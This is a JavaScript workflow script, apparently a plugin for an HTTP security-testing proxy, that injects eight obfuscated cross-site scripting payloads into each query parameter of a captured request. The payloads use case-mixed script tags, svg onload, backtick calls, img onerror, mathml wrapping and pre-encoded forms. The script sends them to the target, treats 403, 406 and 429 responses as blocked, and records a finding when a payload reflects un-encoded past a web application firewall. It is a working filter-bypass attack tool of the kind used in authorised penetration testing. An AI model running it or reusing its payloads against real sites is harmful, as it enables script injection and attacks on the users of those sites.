/**
 * ============================================================================
 *  ACTIVE WORKFLOW — XSS Variant: WAF / Filter Bypass
 * ============================================================================
 *  WHAT IT DOES
 *    When a plain payload is blocked/encoded, this tries obfuscated variants
 *    (case-mix, no-space, no-parens, backtick, entity, unicode, SVG/mathML tags)
 *    and reports which bypass REFLECTS un-encoded — telling you the filter's gap.
 *
 *  HOW TO RUN  (ACTIVE — right-click a request)
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("no request"); return; }
  const rid = Math.random().toString(36).slice(2, 8);
  const m = "wb" + rid;
  const payloads = [
    `${m}<sCrIpT>alert(${rid})</sCrIpT>`,                       // case-mix
    `${m}<svg/onload=alert(${rid})>`,                            // slash instead of space
    `${m}<svg onload=alert\`${rid}\`>`,                          // backtick call, no parens
    `${m}<img src=x onerror=alert(${rid})>`,                     // img vector
    `${m}<x onclick=alert(${rid})>click`,                        // uncommon tag + handler
    `${m}<svg><animate onbegin=alert(${rid}) attributeName=x dur=1s>`, // animate
    `${m}<math><mtext></mtext><script>alert(${rid})</script>`,  // mathml wrap
    `${m}%3Csvg%20onload%3Dalert(${rid})%3E`,                    // pre-url-encoded
  ];
  const bodyStr = (b) => { try { if (b && b.toText) return b.toText(); if (b && b.toRaw) return sdk.asString(b.toRaw()); return b ? sdk.asString(b) : ""; } catch (e) { return ""; } };
  const params = (request.getQuery() || "").split("&").filter(Boolean).map((p) => p.split("=")[0]);
  if (!params.length) { sdk.console.log("WAF-bypass XSS: no query params."); return; }
  const send = async (name, pl) => {
    const spec = request.toSpec();
    const parts = (request.getQuery() || "").split("&").filter(Boolean);
    let done = false;
    const q = parts.map((p) => { const n = p.split("=")[0]; if (n === name) { done = true; return n + "=" + encodeURIComponent(pl); } return p; });
    if (!done) q.push(name + "=" + encodeURIComponent(pl));
    try { spec.setQuery(q.join("&")); } catch (e) { try { spec.setPath(request.getPath() + "?" + q.join("&")); } catch (e2) {} }
    return sdk.requests.send(spec);
  };
  let hit = false;
  for (const name of params) for (const pl of payloads) {
    let res; try { res = await send(name, pl); } catch (e) { continue; }
    const code = res.response.getCode();
    const body = bodyStr(res.response.getBody());
    if (code === 403 || code === 406 || code === 429) { sdk.console.log(`[XSS/waf] "${name}" blocked (${code}) for: ${pl.slice(0,40)}`); continue; }
    // Strip our marker prefix to compare the dangerous remainder.
    const danger = pl.slice(m.length);
    if (body && body.indexOf(danger) !== -1) {
      hit = true;
      sdk.console.log(`[XSS/waf] BYPASS on "${name}": ${pl}`);
      await sdk.findings.create({ title: `XSS filter bypass — "${name}"`, description: `Parameter "${name}" on ${request.getMethod()} ${request.getPath()} (${request.getHost()}) let an obfuscated XSS payload through un-encoded:\n  ${pl}\nThe filter/WAF has a gap. Confirm in a browser. See payloads/xss/waf-bypass.txt + csp-bypass.txt.`, reporter: "Active: XSS WAF Bypass", request: res.request });
      break;
    }
  }
  if (!hit) sdk.console.log("WAF-bypass XSS: no obfuscated variant reflected un-encoded.");
}
